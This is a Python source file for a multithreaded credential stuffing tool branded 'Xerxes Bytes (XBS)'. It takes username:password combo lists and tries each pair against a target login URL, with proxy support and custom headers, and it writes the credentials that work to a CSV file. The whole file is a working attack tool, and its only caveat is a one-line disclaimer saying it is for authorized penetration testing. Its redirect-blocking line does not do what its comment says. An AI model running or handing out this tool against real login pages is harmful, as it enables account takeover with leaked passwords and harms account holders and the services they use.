#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════╗
║    CREDENTIAL STUFFING TESTER — Xerxes Bytes (XBS)       ║
║   "We will find a way, or we will make a way."           ║
╚══════════════════════════════════════════════════════════╝

Tests username:password combo lists against HTTP login endpoints.
Supports custom field names, success detection, headers, and proxies.
Built for authorized penetration testing environments only.

Author  : Xerxes Bytes (XBS)
GitHub  : https://github.com/ZopIros
"""

import argparse
import sys
import threading
import time
import urllib.request
import urllib.error
import urllib.parse
import json
import csv
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

# ─── ANSI Colors ────────────────────────────────────────────────────────────
R  = "\033[91m"
G  = "\033[92m"
Y  = "\033[93m"
B  = "\033[94m"
M  = "\033[95m"
C  = "\033[96m"
W  = "\033[97m"
DIM = "\033[2m"
RST = "\033[0m"
BOLD = "\033[1m"

BANNER = f"""
{G}{BOLD}╔══════════════════════════════════════════════════════════╗
║  CREDENTIAL STUFFING TESTER  ⚔️  Xerxes Bytes (XBS)      ║
║   "We will find a way, or we will make a way."           ║
╚══════════════════════════════════════════════════════════╝{RST}
{DIM}  For authorized penetration testing only.{RST}
"""

# ─── Loader ─────────────────────────────────────────────────────────────────

def load_combos(path: str) -> list[tuple[str, str]]:
    """Load user:pass combos from a file. Supports colon or tab delimiters."""
    combos = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for lineno, line in enumerate(f, 1):
                line = line.rstrip("\r\n")
                if not line or line.startswith("#"):
                    continue
                if ":" in line:
                    parts = line.split(":", 1)
                elif "\t" in line:
                    parts = line.split("\t", 1)
                else:
                    print(f"{Y}[!] Skipping line {lineno}: no delimiter found: {line[:40]}{RST}")
                    continue
                combos.append((parts[0].strip(), parts[1].strip()))
    except FileNotFoundError:
        print(f"{R}[!] Combo file not found: {path}{RST}")
        sys.exit(1)
    return combos


def load_extra_headers(raw: str) -> dict:
    """Parse 'Key: Value; Key2: Value2' header string."""
    headers = {}
    if raw:
        for part in raw.split(";"):
            if ":" in part:
                k, v = part.split(":", 1)
                headers[k.strip()] = v.strip()
    return headers


# ─── HTTP Tester ─────────────────────────────────────────────────────────────

def make_request(url: str, method: str, payload: dict,
                 extra_headers: dict, json_mode: bool,
                 success_str: str, fail_str: str,
                 timeout: int, proxy: str | None) -> tuple[bool, int, str]:
    """
    Send an authentication request and return (success, status_code, redirect_url).
    """
    if json_mode:
        data  = json.dumps(payload).encode()
        ctype = "application/json"
    else:
        data  = urllib.parse.urlencode(payload).encode()
        ctype = "application/x-www-form-urlencoded"

    req = urllib.request.Request(url, data=data if method == "POST" else None, method=method)
    req.add_header("Content-Type",  ctype)
    req.add_header("User-Agent",    "Mozilla/5.0 (XBS-CredStuffingTester/1.0)")
    req.add_header("Accept",        "*/*")
    for k, v in extra_headers.items():
        req.add_header(k, v)

    if proxy:
        handler = urllib.request.ProxyHandler({"http": proxy, "https": proxy})
        opener  = urllib.request.build_opener(handler)
    else:
        opener = urllib.request.build_opener()

    # Don't follow redirects automatically
    opener.addhandler = lambda *a, **kw: None

    try:
        resp      = opener.open(req, timeout=timeout)
        body      = resp.read(4096).decode("utf-8", errors="ignore")
        status    = resp.status
        final_url = resp.geturl()

        # Success logic
        if success_str and success_str.lower() in body.lower():
            return True, status, final_url
        if fail_str and fail_str.lower() in body.lower():
            return False, status, final_url
        # Heuristic: 200 and not redirected back to login
        if status == 200 and "login" not in final_url.lower():
            return True, status, final_url
        return False, status, final_url

    except urllib.error.HTTPError as e:
        return False, e.code, ""
    except urllib.error.URLError:
        return False, 0, ""
    except Exception:
        return False, 0, ""


# ─── Stuffing Engine ─────────────────────────────────────────────────────────

class CredStuffingTester:
    def __init__(self, args):
        self.url          = args.url
        self.combos       = load_combos(args.combos)
        self.user_field   = args.user_field
        self.pass_field   = args.pass_field
        self.method       = args.method.upper()
        self.json_mode    = args.json
        self.success_str  = args.success
        self.fail_str     = args.fail
        self.threads      = args.threads
        self.delay        = args.delay
        self.timeout      = args.timeout
        self.proxy        = args.proxy
        self.output       = args.output
        self.verbose      = args.verbose
        self.extra_heads  = load_extra_headers(args.headers or "")
        self._lock        = threading.Lock()
        self._stop        = threading.Event()
        self.valid        = []
        self.tried        = 0
        self._start       = 0.0

    def _test_combo(self, username: str, password: str):
        if self._stop.is_set():
            return
        if self.delay > 0:
            time.sleep(self.delay)

        payload = {self.user_field: username, self.pass_field: password}
        success, status, redir = make_request(
            self.url, self.method, payload, self.extra_heads,
            self.json_mode, self.success_str, self.fail_str,
            self.timeout, self.proxy
        )

        with self._lock:
            self.tried += 1
            elapsed = time.time() - self._start
            rate    = self.tried / elapsed if elapsed > 0 else 0
            if self.verbose:
                sym = G + "[✓]" + RST if success else DIM + "[-]" + RST
                print(f"\r  {sym}  {username}:{password:<20}  HTTP {status}  |  {self.tried:,} tried  {rate:.0f}/s   ", end="", flush=True)

        if success:
            with self._lock:
                self.valid.append((username, password, status))
            print(f"\n{G}{BOLD}  [✓] VALID  {username}:{password}  (HTTP {status})  ← {redir}{RST}")

    def run(self):
        print(f"\n{Y}[*]{RST} Target    : {BOLD}{self.url}{RST}")
        print(f"{Y}[*]{RST} Combos    : {len(self.combos):,}")
        print(f"{Y}[*]{RST} Method    : {self.method}  {'(JSON)' if self.json_mode else '(form-data)'}")
        print(f"{Y}[*]{RST} Threads   : {self.threads}")
        print(f"{Y}[*]{RST} Fields    : {self.user_field} / {self.pass_field}")
        if self.proxy:
            print(f"{Y}[*]{RST} Proxy     : {self.proxy}")
        print(f"\n{B}[~]{RST} Starting credential stuffing...\n")

        self._start = time.time()
        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = [ex.submit(self._test_combo, u, p) for u, p in self.combos]
            for f in as_completed(futures):
                pass

        elapsed = time.time() - self._start
        print()

        print(f"\n{C}{'═'*56}{RST}")
        if self.valid:
            print(f"{G}{BOLD}  [+] VALID CREDENTIALS ({len(self.valid)} found):{RST}")
            for u, p, s in self.valid:
                print(f"      {G}{u}:{p}  (HTTP {s}){RST}")
        else:
            print(f"{R}  [-] No valid credentials found.{RST}")
        print(f"{DIM}  Tested {self.tried:,} combos in {elapsed:.2f}s.{RST}")
        print(f"{C}{'═'*56}{RST}")

        if self.output and self.valid:
            self._save_results()

    def _save_results(self):
        ts   = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = self.output if self.output.endswith(".csv") else f"{self.output}_{ts}.csv"
        with open(path, "w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["username", "password", "http_status"])
            w.writerows(self.valid)
        print(f"\n{G}[+]{RST} Results saved to {path}")


# ─── CLI ─────────────────────────────────────────────────────────────────────

def main():
    print(BANNER)
    parser = argparse.ArgumentParser(
        description="Credential Stuffing Tester — Xerxes Bytes (XBS)"
    )
    parser.add_argument("-u",  "--url",         required=True, help="Target login URL")
    parser.add_argument("-c",  "--combos",      required=True, help="Combo file (user:pass per line)")
    parser.add_argument("--user-field",         default="username",  help="Form username field (default: username)")
    parser.add_argument("--pass-field",         default="password",  help="Form password field (default: password)")
    parser.add_argument("-m",  "--method",      default="POST",      help="HTTP method (default: POST)")
    parser.add_argument("-j",  "--json",        action="store_true", help="Send payload as JSON")
    parser.add_argument("--success",            default="",          help="Response body string indicating success")
    parser.add_argument("--fail",               default="",          help="Response body string indicating failure")
    parser.add_argument("-T",  "--threads",     type=int, default=5, help="Thread count (default: 5)")
    parser.add_argument("--delay",              type=float, default=0, help="Delay between requests (seconds)")
    parser.add_argument("--timeout",            type=int, default=8,   help="Request timeout (seconds)")
    parser.add_argument("--proxy",              default=None,          help="Proxy URL (e.g. http://127.0.0.1:8080)")
    parser.add_argument("--headers",            default="",            help="Extra headers 'Key:Val; Key2:Val2'")
    parser.add_argument("-o",  "--output",      default=None,          help="Save valid creds to CSV file")
    parser.add_argument("-v",  "--verbose",     action="store_true",   help="Show each attempt")
    args = parser.parse_args()

    tester = CredStuffingTester(args)
    tester.run()


if __name__ == "__main__":
    main()
